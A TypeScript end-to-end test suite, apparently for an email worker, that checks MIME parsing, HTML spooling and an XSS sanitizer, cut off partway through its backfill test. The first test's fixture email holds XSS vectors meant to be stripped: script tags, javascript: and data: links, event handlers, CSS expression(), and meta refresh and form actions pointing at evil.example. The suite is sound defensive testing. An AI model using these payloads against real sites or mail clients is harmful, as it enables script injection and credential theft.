/**
 * RS #580: Enterprise Email MIME v2, HTML Spool, Zero-XSS Sanitizer, Inline cid:,
 * RFC 5322 Date, Idempotent In-Place Backfill, Large Mailbox UID Search (3200+),
 * and daemon_storage email-html-spool Stats + Orphan GC E2E Test Suite.
 */
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { Database } from "bun:sqlite";
import { createHash } from "node:crypto";
import {
  existsSync,
  lstatSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  symlinkSync,
  utimesSync,
  writeFileSync,
} from "node:fs";
import net from "node:net";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";

const REPO_ROOT = resolve(import.meta.dir, "..", "..", "..");
const BUILD_EMAIL_SCRIPT = join(REPO_ROOT, "scripts", "v4", "build-rul-email-worker.sh");
const BUILD_DAEMON_SCRIPT = join(REPO_ROOT, "scripts", "v4", "build-rul-daemon.sh");
const BUILD_WORKER_SCRIPT = join(REPO_ROOT, "scripts", "v4", "build-rul-worker.sh");
const LEGACY_SCHEMA = join(REPO_ROOT, "rul-core", "db", "legacy_schema.sql");

const TINY_PNG = Buffer.from(
  "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de" +
    "0000000c49444154789c63f8cf0000000300015b12676f0000000049454e44ae426082",
  "hex",
);

function sha256Hex(buf: Buffer | string): string {
  return createHash("sha256").update(buf).digest("hex");
}

function buildBin(script: string, outDir: string): string {
  const res = Bun.spawnSync(["bash", script, outDir], {
    cwd: REPO_ROOT,
    stdout: "pipe",
    stderr: "pipe",
  });
  if (res.exitCode !== 0) {
    throw new Error(`Build failed for ${script}:\n${res.stderr.toString()}`);
  }
  const lines = res.stdout.toString().trim().split("\n");
  return lines[lines.length - 1]!.trim();
}

function createBaseDb(dataDir: string): Database {
  const dbPath = join(dataDir, "rustsale.db");
  const db = new Database(dbPath, { create: true });
  const sql = readFileSync(LEGACY_SCHEMA, "utf8");
  for (const part of sql.split(/^-- @@.*$/m)) {
    if (part.trim()) db.exec(part);
  }
  return db;
}

interface StoredMail {
  uid: number;
  raw: Buffer;
}

class SimpleMockImap {
  server: net.Server;
  port = 0;
  uidValidity = 777001;
  msgs = new Map<number, StoredMail>();
  extraSearchUids: number[] = [];
  fetchedUids: number[] = [];

  constructor(private expectedUser: string, private expectedPass: string) {
    this.server = net.createServer((sock) => this.handleConn(sock));
  }

  addMail(uid: number, raw: string | Buffer) {
    const buf = typeof raw === "string" ? Buffer.from(raw, "utf8") : raw;
    this.msgs.set(uid, { uid, raw: buf });
  }

  async start(): Promise<number> {
    await new Promise<void>((res) => this.server.listen(0, "127.0.0.1", res));
    this.port = (this.server.address() as net.AddressInfo).port;
    return this.port;
  }

  async stop(): Promise<void> {
    await new Promise<void>((res) => this.server.close(() => res()));
  }

  private handleConn(sock: net.Socket) {
    let buf = "";
    const send = (s: string) => {
      if (!sock.destroyed) sock.write(s + "\r\n");
    };
    send("* OK Mock IMAP4rev1 Ready");
    sock.on("data", (chunk: Buffer) => {
      buf += chunk.toString("latin1");
      let nl: number;
      while ((nl = buf.indexOf("\r\n")) >= 0) {
        const line = buf.slice(0, nl);
        buf = buf.slice(nl + 2);
        if (!line.trim()) continue;
        const sp = line.indexOf(" ");
        if (sp < 0) continue;
        const tag = line.slice(0, sp);
        const rest = line.slice(sp + 1);
        const up = rest.toUpperCase();

        if (up.startsWith("CAPABILITY")) {
          send("* CAPABILITY IMAP4rev1");
          send(`${tag} OK CAPABILITY completed`);
        } else if (up.startsWith("LOGIN ")) {
          const m = rest.match(/^LOGIN\s+"([^"]*)"\s+"([^"]*)"/i);
          if (m && m[1] === this.expectedUser && m[2] === this.expectedPass) {
            send(`${tag} OK LOGIN completed`);
          } else {
            send(`${tag} NO LOGIN failed`);
          }
        } else if (up.startsWith("SELECT ")) {
          const allUids = this.allSortedUids();
          send(`* ${allUids.length} EXISTS`);
          send(`* OK [UIDVALIDITY ${this.uidValidity}] UIDs valid`);
          send(`${tag} OK [READ-WRITE] SELECT completed`);
        } else if (up.startsWith("UID SEARCH ")) {
          let minUid = 1;
          const m = rest.match(/UID\s+(\d+):/i);
          if (m) minUid = Number(m[1]);
          const matched = this.allSortedUids().filter((u) => u >= minUid);
          send(`* SEARCH${matched.length ? " " + matched.join(" ") : ""}`);
          send(`${tag} OK UID SEARCH completed`);
        } else if (up.startsWith("UID FETCH ")) {
          const m = rest.match(/^UID FETCH\s+(\d+)/i);
          const uid = m ? Number(m[1]) : 0;
          this.fetchedUids.push(uid);
          const item = this.msgs.get(uid);
          if (item) {
            const head = `* 1 FETCH (UID ${uid} FLAGS (\\Seen) BODY[] {${item.raw.length}}\r\n`;
            sock.write(Buffer.concat([Buffer.from(head, "latin1"), item.raw, Buffer.from(")\r\n", "latin1")]));
          }
          send(`${tag} OK UID FETCH completed`);
        } else if (up.startsWith("LOGOUT")) {
          send("* BYE Logging out");
          send(`${tag} OK LOGOUT completed`);
          sock.end();
        } else {
          send(`${tag} OK`);
        }
      }
    });
  }

  private allSortedUids(): number[] {
    const s = new Set<number>(this.extraSearchUids);
    for (const k of this.msgs.keys()) s.add(k);
    return Array.from(s).sort((a, b) => a - b);
  }
}

class NdjsonClient {
  proc: ReturnType<typeof Bun.spawn>;
  private buf = "";
  private nextId = 1;
  private pending = new Map<string, (msg: any) => void>();
  events: any[] = [];

  constructor(bin: string, args: string[], env: Record<string, string> = {}, cwd?: string) {
    this.proc = Bun.spawn([bin, ...args], {
      cwd,
      stdin: "pipe",
      stdout: "pipe",
      stderr: "pipe",
      env: { ...process.env, ...env },
    });
    void this.pump();
  }

  private async pump() {
    const reader = (this.proc.stdout as ReadableStream<Uint8Array>).getReader();
    const dec = new TextDecoder();
    try {
      while (true) {
        const { value, done } = await reader.read();
        if (done) break;
        this.buf += dec.decode(value, { stream: true });
        let nl: number;
        while ((nl = this.buf.indexOf("\n")) >= 0) {
          const line = this.buf.slice(0, nl).trim();
          this.buf = this.buf.slice(nl + 1);
          if (!line) continue;
          try {
            const msg = JSON.parse(line);
            if (msg.event !== undefined) {
              this.events.push(msg);
              continue;
            }
            const k = String(msg.id ?? "");
            const fn = this.pending.get(k);
            if (fn) {
              this.pending.delete(k);
              fn(msg);
            }
          } catch {
            // ignore non-JSON
          }
        }
      }
    } finally {
      reader.releaseLock();
    }
  }

  async call(op: string, args?: Record<string, unknown>, target?: string, timeoutMs = 20_000): Promise<any> {
    const id = this.nextId++;
    const req: Record<string, unknown> = { id, op };
    if (target !== undefined) req.target = target;
    if (args !== undefined) req.args = args;
    return await new Promise((res, rej) => {
      const t = setTimeout(() => {
        this.pending.delete(String(id));
        rej(new Error(`Timeout on ${op}`));
      }, timeoutMs);
      this.pending.set(String(id), (msg) => {
        clearTimeout(t);
        res(msg);
      });
      (this.proc.stdin as any).write(JSON.stringify(req) + "\n");
    });
  }

  async stop() {
    try {
      (this.proc.stdin as any).end();
    } catch {
      // ignore
    }
    const raced = await Promise.race([
      this.proc.exited.then(() => "exited"),
      Bun.sleep(3000).then(() => "timeout"),
    ]);
    if (raced === "timeout") {
      this.proc.kill("SIGKILL");
      await this.proc.exited;
    }
  }
}

describe("RS #580: Enterprise Email MIME v2, HTML Spool, Zero-XSS Sanitizer, cid:, RFC 5322 Date, Backfill & GC", () => {
  let tmpRoot = "";
  let emailBin = "";
  let daemonBin = "";
  let workerBin = "";

  beforeAll(() => {
    tmpRoot = mkdtempSync(join(tmpdir(), "rs580-e2e-"));
    const binDir = join(tmpRoot, "bins");
    mkdirSync(binDir, { recursive: true });
    emailBin = buildBin(BUILD_EMAIL_SCRIPT, join(binDir, "email"));
    daemonBin = buildBin(BUILD_DAEMON_SCRIPT, join(binDir, "daemon"));
    workerBin = buildBin(BUILD_WORKER_SCRIPT, join(binDir, "worker"));
  });

  afterAll(() => {
    rmSync(tmpRoot, { recursive: true, force: true });
  });

  test("1. Binance/MSO html_to_clean_text, Zero-XSS sanitizer, 3-layer nested multipart + cid:, RFC 5322 Date, List-Unsubscribe, authSummary, dedup, symlink defense & 2 MiB cap", async () => {
    const dataDir = join(tmpRoot, "case1");
    mkdirSync(dataDir, { recursive: true });
    createBaseDb(dataDir).close();

    const imap = new SimpleMockImap("user@rsale.test", "secret-pass-580");
    const imapPort = await imap.start();

    // Mail 1: Binance/MSO HTML-only nightmare + XSS vectors + remote image + RFC 5322 Date 2023 + List-Unsubscribe + Auth-Results
    const binanceHtml = [
      "<!DOCTYPE html><html><head>",
      "<title>DO NOT LEAK TITLE</title>",
      "<meta charset=\"utf-8\">",
      "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example/phish\">",
      "<link rel=\"stylesheet\" href=\"https://evil.example/x.css\">",
      "<style>",
      "@import url(https://evil.example/imp.css);",
      "body { background: #fff; border-radius: 8px; position: fixed; top: 0; }",
      ".x { pos/*bypass*/ition: absolute; width: expr/*bypass*/ession(alert(1)); behavior: url(xss.htc); background-image: url(javascript:alert(2)); }",
      ".hero { background-image: url('https://cdn.binance.com/hero.png'); }",
      "</style>",
      "</head><body>",
      "<!--[if gte mso 9]><xml><o:PixelsPerInch>96</o:PixelsPerInch></xml><![endif]-->",
      "<div style=\"display:none;max-height:0;font-size:0;opacity:0;mso-hide:all\">HIDDEN PREHEADER&zwnj;&nbsp;&shy;SECRET</div>",
      "<div style=\"visibility:hidden\">ALSO HIDDEN</div>",
      "<script>window.pwned = 1; alert('xss1');</script>",
      "<iframe src=\"https://evil.example/frame\">IFRAME_SECRET</iframe>",
      "<object data=\"https://evil.example/obj\">OBJ_SECRET</object>",
      "<embed src=\"https://evil.example/emb\">",
      "<applet code=\"Evil.class\">APPLET_SECRET</applet>",
      "<base href=\"https://evil.example/\">",
      "<form action=\"https://evil.example/steal\"><input name=\"pw\"></form>",
      "<noscript><img src=\"https://evil.example/ns.png\">NOSCRIPT_SECRET</noscript>",
      "<table cellpadding=\"8\" bgcolor=\"#ffffff\"><tr><td>",
      "<p>Ch&agrave;o m&ugrave;ng &acirc;n nh&acirc;n &ecirc;m &aacute;i &ocirc;n &iacute;t &oacute;ng &uacute;t &yacute; &Acirc;&Ecirc;&Ocirc; &#x8;&#0;&#127; &ndash; &mdash; &ldquo;Binance&rdquo; &copy; 2023 &euro;100 &pound;50 &#8363; &#x1F680;</p>",
      "<p>Read our policy.</p><div>Binance Team</div>",
      "<a title=\"1 > 0\" href=\"&#106;avascript:alert(1)\" onclick=\"alert(2)\" OnMouseOver=\"alert(3)\">BadLink</a>",
      "<a href=\"  \tJaVaScRiPt:alert(4)\" formaction=\"https://evil.example\">BadLink2</a>",
      "<a href=\"vbscript:msgbox(1)\">BadVbs</a>",
      "<a href=\"data:text/html,<script>alert(5)</script>\">BadDataHtml</a>",
      "<a href=\"data:image/svg+xml,<svg onload=alert(6)>\">BadDataSvg</a>",
      "<img src=\"https://cdn.binance.com/logo.png\" onerror=\"alert(7)\" srcdoc=\"<script>1</script>\" xlink:href=\"javascript:alert(8)\" style=\"position: fixed; color: red; background: linear-gradient(red, blue)\">",
      "<a title=\"x > y\" href=\"https://www.binance.com/vi/support\">SafeLink</a>",
      "</td></tr></table></body></html>",
    ].join("\n");

    const mail1 = [
      "From: =?UTF-8?B?QmluYW5jZSBOaOG6rXQgS8O9?= <notify@binance.com>",
      "To: user@rsale.test",
      "Subject: =?UTF-8?B?VGjDtG5nIGLDoW8gQsOjbyBt4bqtdA==?=",
      "Date: Mon, 15 May 2023 09:30:45 +0700",
      "Message-ID: <binance-1@binance.com>",
      "List-Unsubscribe: <javascript:alert(1)>, <https://binance.com/unsub?t=99>, <mailto:unsub@binance.com>",
      "Authentication-Results: mx.google.com; dkim=pass header.i=@binance.com; spf=pass (google.com); dmarc=pass (p=REJECT)",
      "MIME-Version: 1.0",
      "Content-Type: text/html; charset=UTF-8",
      "Content-Transfer-Encoding: base64",
      "",
      Buffer.from(binanceHtml, "utf8").toString("base64"),
      "",
    ].join("\r\n");
    imap.addMail(1, mail1);

    // Mail 2: 3-layer nested multipart (mixed -> related -> alternative -> text/plain + text/html)
    // + inline cid: PNG (no filename -> inferred .png!) + regular PDF attachment + Leap day rollover Date!
    const html2 = "<html><body><p>Welcome Enterprise</p><img src=\"cid:logo_header@binance.com\" alt=\"Logo\"></body></html>";
    const pdfBytes = Buffer.from("%PDF-1.4\n1 0 obj\n<<>>\nendobj\n", "utf8");
    const mail2 = [
      "From: \"Billing Team\" <billing@vendor.io>",
      "To: user@rsale.test",
      "Subject: Enterprise Invoice #2024",
      "Date: Thu, 29 Feb 2024 23:45:00 -0500 (EST)",
      "Message-ID: <inv-2024@vendor.io>",
      "MIME-Version: 1.0",
      "Content-Type: multipart/mixed; boundary=\"BND_MIXED\"",
      "",
      "--BND_MIXED",
      "Content-Type: multipart/related; boundary=\"BND_REL\"",
      "",
      "--BND_REL",
      "Content-Type: multipart/alternative; boundary=\"BND_ALT\"",
      "",
      "--BND_ALT",
      "Content-Type: text/plain; charset=UTF-8",
      "",
      "Plain invoice body for dual representation.",
      "--BND_ALT",
      "Content-Type: text/html; charset=UTF-8",
      "",
      html2,
      "--BND_ALT--",
      "--BND_REL",
      "Content-Type: image/png",
      "Content-ID: <Logo_Header@Binance.COM>",
      "Content-Disposition: inline",
      "Content-Transfer-Encoding: base64",
      "",
      TINY_PNG.toString("base64"),
      "--BND_REL--",
      "--BND_MIXED",
      "Content-Type: application/pdf; name=\"invoice.pdf\"",
      "Content-Disposition: attachment; filename=\"invoice.pdf\"",
      "Content-Transfer-Encoding: base64",
      "",
      pdfBytes.toString("base64"),
      "--BND_MIXED--",
      "",
    ].join("\r\n");
    imap.addMail(2, mail2);

    // Mail 3: Duplicate HTML of Mail 2 (SHA-256 dedup hit!) + year rollover backward (2023-01-01 +0900 -> 2022-12-31)
    const mail3 = [
      "From: billing@vendor.io",
      "To: user@rsale.test",
      "Subject: Re: Enterprise Invoice #2024",
      "In-Reply-To: <inv-2024@vendor.io>",
      "Date: 1 Jan 2023 00:15:00 +0900",
      "Message-ID: <inv-2024-old-reply@vendor.io>",
      "MIME-Version: 1.0",
      "Content-Type: text/html; charset=UTF-8",
      "",
      html2,
      "",
    ].join("\r\n");
    imap.addMail(3, mail3);

    // Mail 4: Simple non-rich HTML (<p>Hello</p>), 2-digit year + PST + comment, no remote images -> isRichHtml=false, hasRemoteImages=false
    const simpleHtml = "<p>Xin chao don gian</p>";
    const mail4 = [
      "From: friend@example.org",
      "To: user@rsale.test",
      "Subject: Simple Hello",
      "Date: Tue, 5 Dec 23 14:20 PST (Pacific Standard Time)",
      "Message-ID: <simple-4@example.org>",
      "MIME-Version: 1.0",
      "Content-Type: text/html; charset=UTF-8",
      "",
      simpleHtml,
      "",
    ].join("\r\n");
    imap.addMail(4, mail4);

    // Mail 5: Oversized HTML > 2 MiB (2,150,000 bytes) -> safely skipped (hasHtml=false, htmlSpoolPath="")
    const hugeHtml = "<p>Big Email Start</p>" + "<div>" + "A".repeat(2_150_000) + "</div>";
    const mail5 = [
      "From: huge@example.org",
      "To: user@rsale.test",
      "Subject: Huge HTML Over 2 MiB",
      "Date: Wed, 10 May 2023 12:00:00 GMT",
      "Message-ID: <huge-5@example.org>",
      "MIME-Version: 1.0",
      "Content-Type: text/html; charset=UTF-8",
      "",
      hugeHtml,
      "",
    ].join("\r\n");
    imap.addMail(5, mail5);

    // Mail 6: Symlink trap at email-html-spool/<sha256>.html!
    const symHtml = "<p>Symlink Trap Payload 580</p>";
    const symSha = sha256Hex(symHtml);
    const outsideTarget = join(tmpRoot, "outside-target-580.txt");
    writeFileSync(outsideTarget, "ORIGINAL_SECRET_DO_NOT_OVERWRITE");
    mkdirSync(join(dataDir, "email-html-spool"), { recursive: true, mode: 0o700 });
    symlinkSync(outsideTarget, join(dataDir, "email-html-spool", `${symSha}.html`));
    const mail6 = [
      "From: trap@example.org",
      "To: user@rsale.test",
      "Subject: Symlink Trap",
      "Date: Thu, 11 May 2023 08:00:00 UTC",
      "Message-ID: <sym-6@example.org>",
      "MIME-Version: 1.0",
      "Content-Type: text/html; charset=UTF-8",
      "",
      symHtml,
      "",
    ].join("\r\n");
    imap.addMail(6, mail6);

    // Mail 7: 25 inline cid: parts to verify slot limit >= 24 (PM_MAX_ATTS = 32)
    const inlineParts: string[] = [
      "From: gallery@example.org",
      "To: user@rsale.test",
      "Subject: 25 Inline Images",
      "Date: Fri, 12 May 2023 08:00:00 +0000",
      "Message-ID: <gal-25@example.org>",
      "MIME-Version: 1.0",
      "Content-Type: multipart/related; boundary=\"BND_GAL\"",
      "",
      "--BND_GAL",
      "Content-Type: text/html; charset=UTF-8",
      "",
      "<p>Gallery</p><img src=\"cid:img0@gal\">",
    ];
    for (let k = 0; k < 25; k++) {
      const payload = Buffer.concat([TINY_PNG, Buffer.from(`#${k}`)]);
      inlineParts.push(
        "--BND_GAL",
        "Content-Type: image/png",
        `Content-ID: <img${k}@gal>`,
        "Content-Disposition: inline",
        "Content-Transfer-Encoding: base64",
        "",
        payload.toString("base64"),
      );
    }
    inlineParts.push("--BND_GAL--", "");
    imap.addMail(7, inlineParts.join("\r\n"));

    const worker = new NdjsonClient(emailBin, [
      "--data-dir",
      dataDir,
      "--secret-store",
      "file",
      "--stdio",
    ]);

    try {
      // Verify email-html-spool directory exists with 0700 permissions
      const ping = await worker.call("ping");
      expect(ping.ok?.pong).toBe(true);
      const htmlDirStat = statSync(join(dataDir, "email-html-spool"));
      expect(htmlDirStat.isDirectory()).toBe(true);
      expect(htmlDirStat.mode & 0o777).toBe(0o700);

      const saved = await worker.call("email.save", {
        fromEmail: "user@rsale.test",
        fromName: "User RSale",
        smtpHost: "127.0.0.1",
        smtpPort: 2525,
        smtpSecurity: "NONE",
        smtpUsername: "user@rsale.test",
        password: "secret-pass-580",
        imapEnabled: true,
        imapHost: "127.0.0.1",
        imapPort,
        imapSecurity: "NONE",
        imapUsername: "user@rsale.test",
      });
      expect(saved.err).toBeUndefined();
      const accId = saved.ok.channelAccountId;

      const syncRes = await worker.call("email.syncNow", { accountId: accId });
      expect(syncRes.err).toBeUndefined();
      expect(syncRes.ok.ok).toBe(true);
      expect(syncRes.ok.syncedAccounts).toBe(1);
      expect(syncRes.ok.fetchedMessages).toBe(7);
      expect(syncRes.ok.backfilledMessages).toBe(0);

      const db = new Database(join(dataDir, "rustsale.db"), { readonly: true });

      // --- Assert Mail 1 (Binance/MSO + Zero-XSS + Date + List-Unsubscribe + authSummary) ---
      const m1 = db.query("SELECT text_content, content_json, provider_timestamp FROM messages WHERE provider_message_id = '<binance-1@binance.com>'").get() as any;
      expect(m1).toBeTruthy();
      expect(m1.provider_timestamp).toBe("2023-05-15T02:30:45.000Z");

      // Clean plain text checks (fixes #2, #3, #4, #5)
      expect(m1.text_content).not.toContain("96");
      expect(m1.text_content).not.toContain("DO NOT LEAK TITLE");
      expect(m1.text_content).not.toContain("HIDDEN PREHEADER");
      expect(m1.text_content).not.toContain("ALSO HIDDEN");
      expect(m1.text_content).not.toContain('">');
      expect(m1.text_content).not.toContain("\x08");
      expect(m1.text_content).not.toContain("\x00");
      expect(m1.text_content).not.toContain("\x7f");
      expect(m1.text_content).not.toContain("policy.Binance");
      expect(m1.text_content).not.toContain("\n\n\n");
      expect(m1.text_content).toContain("Chào mùng ân nhân êm ái ôn ít óng út ý ÂÊÔ");
      expect(m1.text_content).toContain("– — “Binance” © 2023 €100 £50 ₫ 🚀");
      expect(m1.text_content).toContain("Read our policy.");
      expect(m1.text_content).toContain("Binance Team");
      expect(m1.text_content).toContain("SafeLink");

      const cj1 = JSON.parse(m1.content_json);
      expect(cj1.htmlVersion).toBe(2);
      expect(cj1.fromName).toBe("Binance Nhật Ký");
      expect(cj1.dateHeader).toBe("Mon, 15 May 2023 09:30:45 +0700");
      expect(cj1.hasHtml).toBe(true);
      expect(cj1.isRichHtml).toBe(true);
      expect(cj1.hasRemoteImages).toBe(true);
      expect(cj1.htmlSpoolPath).toMatch(/^email-html-spool\/[0-9a-f]{64}\.html$/);
      expect(cj1.listUnsubscribe).toBe("https://binance.com/unsub?t=99");
      expect(cj1.authSummary).toBe("spf=pass; dkim=pass; dmarc=pass");
      expect(cj1.cidMap).toEqual({});

      // Read sanitized HTML spool file and verify Zero-XSS & 0600 permissions
      const html1Abs = join(dataDir, cj1.htmlSpoolPath);
      const html1Stat = statSync(html1Abs);
      expect(html1Stat.mode & 0o777).toBe(0o600);
      const html1 = readFileSync(html1Abs, "utf8");
      expect(cj1.htmlSpoolPath).toBe(`email-html-spool/${sha256Hex(html1)}.html`);
      const lower1 = html1.toLowerCase();
      expect(lower1).not.toContain("<script");
      expect(lower1).not.toContain("window.pwned");
      expect(lower1).not.toContain("<iframe");
      expect(lower1).not.toContain("iframe_secret");
      expect(lower1).not.toContain("<object");
      expect(lower1).not.toContain("<embed");
      expect(lower1).not.toContain("<applet");
      expect(lower1).not.toContain("<base");
      expect(lower1).not.toContain("<form");
      expect(lower1).not.toContain("<noscript");
      expect(lower1).not.toContain("http-equiv");
      expect(lower1).not.toContain("<link");
      expect(lower1).not.toContain("onclick");
      expect(lower1).not.toContain("onmouseover");
      expect(lower1).not.toContain("onerror");
      expect(lower1).not.toContain("srcdoc");
      expect(lower1).not.toContain("formaction");
      expect(lower1).not.toContain("xlink:href");
      expect(lower1).not.toContain("javascript:");
      expect(lower1).not.toContain("vbscript:");
      expect(lower1).not.toContain("data:text/html");
      expect(lower1).not.toContain("data:image/svg+xml");
      expect(lower1).not.toContain("position: fixed");
      expect(lower1).not.toContain("position:fixed");
      expect(lower1).not.toContain("position: absolute");
      expect(lower1).not.toContain("expression(");
      expect(lower1).not.toContain("@import");
      expect(lower1).not.toContain("behavior:");
      expect(html1).toContain("https://www.binance.com/vi/support");
      expect(html1).toContain("https://cdn.binance.com/logo.png");

      // --- Assert Mail 2 (3-layer nested multipart + dual representation + inline cid: + PDF + Leap day rollover) ---
      const m2 = db.query("SELECT id, conversation_id, text_content, content_json, provider_timestamp, content_type FROM messages WHERE provider_message_id = '<inv-2024@vendor.io>'").get() as any;
      expect(m2).toBeTruthy();
      expect(m2.provider_timestamp).toBe("2024-03-01T04:45:00.000Z");
      expect(m2.text_content).toBe("Plain invoice body for dual representation.");
      expect(m2.content_type).toBe("file"); // regular PDF attachment, NOT inline image
      const cj2 = JSON.parse(m2.content_json);
      expect(cj2.htmlVersion).toBe(2);
      expect(cj2.fromName).toBe("Billing Team");
      expect(cj2.hasHtml).toBe(true);
      expect(cj2.isRichHtml).toBe(true);
      expect(cj2.hasRemoteImages).toBe(false); // only cid: image, NOT http(s)
      const pngSha = sha256Hex(TINY_PNG);
      expect(cj2.cidMap["logo_header@binance.com"]).toBe(`attachments-spool/${pngSha}.png`);
      expect(existsSync(join(dataDir, `attachments-spool/${pngSha}.png`))).toBe(true);

      const atts2 = db.query("SELECT file_name, mime_type, local_path, metadata_json FROM message_attachments WHERE message_id = ? ORDER BY id ASC").all(m2.id) as any[];
      expect(atts2.length).toBe(2);
      const inlineAtt = atts2.find((a) => a.local_path === `attachments-spool/${pngSha}.png`);
      expect(inlineAtt).toBeTruthy();
      expect(JSON.parse(inlineAtt.metadata_json)).toEqual({ sha256: pngSha, inlineCid: "logo_header@binance.com" });
      const pdfAtt = atts2.find((a) => a.file_name === "invoice.pdf");
      expect(pdfAtt).toBeTruthy();
      expect(pdfAtt.local_path).toBe(`attachments-spool/${sha256Hex(pdfBytes)}.pdf`);

      // --- Assert Mail 3 (SHA-256 HTML dedup + year rollover backward + conversation MAX timestamp doesn't regress!) ---
      const m3 = db.query("SELECT conversation_id, content_json, provider_timestamp FROM messages WHERE provider_message_id = '<inv-2024-old-reply@vendor.io>'").get() as any;
      expect(m3.provider_timestamp).toBe("2022-12-31T15:15:00.000Z");
      expect(m3.conversation_id).toBe(m2.conversation_id);
      const cj3 = JSON.parse(m3.content_json);
      expect(cj3.htmlSpoolPath).toBe(cj2.htmlSpoolPath); // Exact SHA-256 dedup hit!
      const conv2 = db.query("SELECT last_message_at FROM channel_conversations WHERE id = ?").get(m2.conversation_id) as any;
      expect(conv2.last_message_at).toBe("2024-03-01T04:45:00.000Z"); // MAX preserved, did NOT roll back to 2022!

      // --- Assert Mail 4 (Simple non-rich HTML + 2-digit year + PST) ---
      const m4 = db.query("SELECT text_content, content_json, provider_timestamp FROM messages WHERE provider_message_id = '<simple-4@example.org>'").get() as any;
      expect(m4.provider_timestamp).toBe("2023-12-05T22:20:00.000Z");
      expect(m4.text_content).toBe("Xin chao don gian");
      const cj4 = JSON.parse(m4.content_json);
      expect(cj4.hasHtml).toBe(true);
      expect(cj4.isRichHtml).toBe(false);
      expect(cj4.hasRemoteImages).toBe(false);

      // --- Assert Mail 5 (Oversized > 2 MiB HTML safely skipped) ---
      const m5 = db.query("SELECT text_content, content_json FROM messages WHERE provider_message_id = '<huge-5@example.org>'").get() as any;
      expect(m5.text_content).toContain("Big Email Start");
      const cj5 = JSON.parse(m5.content_json);
      expect(cj5.hasHtml).toBe(false);
      expect(cj5.htmlSpoolPath).toBe("");
      expect(cj5.htmlVersion).toBe(2);

      // --- Assert Mail 6 (Symlink O_NOFOLLOW + statx defense) ---
      const m6 = db.query("SELECT content_json FROM messages WHERE provider_message_id = '<sym-6@example.org>'").get() as any;
      const cj6 = JSON.parse(m6.content_json);
      expect(cj6.hasHtml).toBe(false);
      expect(cj6.htmlSpoolPath).toBe("");
      expect(readFileSync(outsideTarget, "utf8")).toBe("ORIGINAL_SECRET_DO_NOT_OVERWRITE");

      // --- Assert Mail 7 (25 inline cid: parts >= 24!) ---
      const m7 = db.query("SELECT id, content_json FROM messages WHERE provider_message_id = '<gal-25@example.org>'").get() as any;
      const cj7 = JSON.parse(m7.content_json);
      expect(Object.keys(cj7.cidMap).length).toBe(25);
      expect(cj7.cidMap["img24@gal"]).toMatch(/^attachments-spool\/[0-9a-f]{64}\.png$/);
      const cnt7 = db.query("SELECT COUNT(*) AS c FROM message_attachments WHERE message_id = ?").get(m7.id) as any;
      expect(cnt7.c).toBe(25);

      db.close();
    } finally {
      await worker.stop();
      await imap.stop();
    }
  });

  test("2. Idempotent In-Place Backfill (auto 1-time + explicit 2-pass 0 duplicates) & Large Mailbox 3,200 UIDs", async () => {
    const dataDir = join(tmpRoot, "case2");
    mkdirSync(dataDir, { recursive: true });
    createBaseDb(dataDir).close();

    const imap = new SimpleMockImap("bf@rsale.test", "bf-pass-580");
    const imapPort = await imap.start();

    const legacyMail1 = [
      "From: \"Binance Support\" <support@binance.com>",
      "To: bf@rsale.test",
      "Subject: Legacy HTML Backfill #1",
      "Date: Wed, 20 Sep 2023 15:00:00 +0700",
      "Message-ID: <bf-msg-1@binance.com>",
      "MIME-Version: 1.0",
      "Content-Type: multipart/related; boundary=\"BF1\"",
      "",
      "--BF1",
      "Content-Type: text/html; charset=UTF-8",
      "",
      "<!--[if gte mso 9]><xml><o:PixelsPerInch>96</o:PixelsPerInch></xml><![endif]--><p>Backfilled clean body</p><img src=\"cid:icon1@binance.com\">",
      "--BF1",
      "Content-Type: image/png",
      "Content-ID: <icon1@binance.com>",
      "Content-Disposition: inline",
      "Content-Transfer-Encoding: base64",
      "",
      TINY_PNG.toString("base64"),
      "--BF1--",
      "",
    ].join("\r\n");

    const legacyMail2 = [
      "From: ops@vendor.test",
      "To: bf@rsale.test",
      "Subject: Legacy HTML Backfill #2",
      "Date: Thu, 21 Sep 2023 10:00:00 UTC",
      "Message-ID: <bf-msg-2@vendor.test>",
      "MIME-Version: 1.0",
      "Content-Type: text/html; charset=UTF-8",
      "",
      "<table><tr><td>Explicit Backfill Body #2</td></tr></table>",
      "",
    ].join("\r\n");

    imap.addMail(101, legacyMail1);
    imap.addMail(102, legacyMail2);

    const worker = new NdjsonClient(emailBin, [
      "--data-dir",
      dataDir,
      "--secret-store",
      "file",
      "--stdio",
    ]);

    try {
      const saved = await worker.call("email.save", {
        fromEmail: "bf@rsale.test",
        smtpHost: "127.0.0.1",
        smtpPort: 2525,
        smtpSecurity: "NONE",
        smtpUsername: "bf@rsale.test",
        password: "bf-pass-580",
        imapEnabled: true,
        imapHost: "127.0.0.1",
        imapPort,
        imapSecurity: "NONE",
        imapUsername: "bf@rsale.test",
      });
      const accId = saved.ok.channelAccountId;

      // Seed DB to look like a v1 account that already synced UID 101 (with broken v1 text & wrong timestamp & no htmlVersion)
      const rwDb = new Database(join(dataDir, "rustsale.db"));
      rwDb.exec(`
        UPDATE email_accounts SET last_uidvalidity = ${imap.uidValidity}, last_uid = 102 WHERE channel_account_id = ${accId};
        INSERT INTO channel_conversations (id, channel_account_id, external_thread_id, kind, title, status, last_message_at, created_at, updated_at)
        VALUES (501, ${accId}, 'support@binance.com|legacy html backfill #1', 'email_thread', 'Legacy HTML Backfill #1', 'active', '2026-12-23T00:00:00.000Z', '2026-12-23T00:00:00.000Z', '2026-12-23T00:00:00.000Z');
        INSERT INTO messages (id, conversation_id, direction, provider_message_id, content_type, text_content, content_json, provider_timestamp, ingested_at, status)
        VALUES (901, 501, 'inbound', '<bf-msg-1@binance.com>', 'text', '96 garbage old text', '{"subject":"Legacy HTML Backfill #1","from":"support@binance.com"}', '2026-12-23T00:00:00.000Z', '2026-12-23T00:00:00.000Z', 'received');
      `);
      rwDb.close();

      // 2a. Normal syncNow (NO backfillHtml arg) -> triggers 1-time automatic backfill!
      const autoRes = await worker.call("email.syncNow", { accountId: accId });
      expect(autoRes.err).toBeUndefined();
      expect(autoRes.ok.syncedAccounts).toBe(1);
      expect(autoRes.ok.backfilledMessages).toBe(1); // Msg 901 updated in-place!
      expect(autoRes.ok.fetchedMessages).toBe(1); // UID 102 newly ingested

      const check1 = new Database(join(dataDir, "rustsale.db"), { readonly: true });
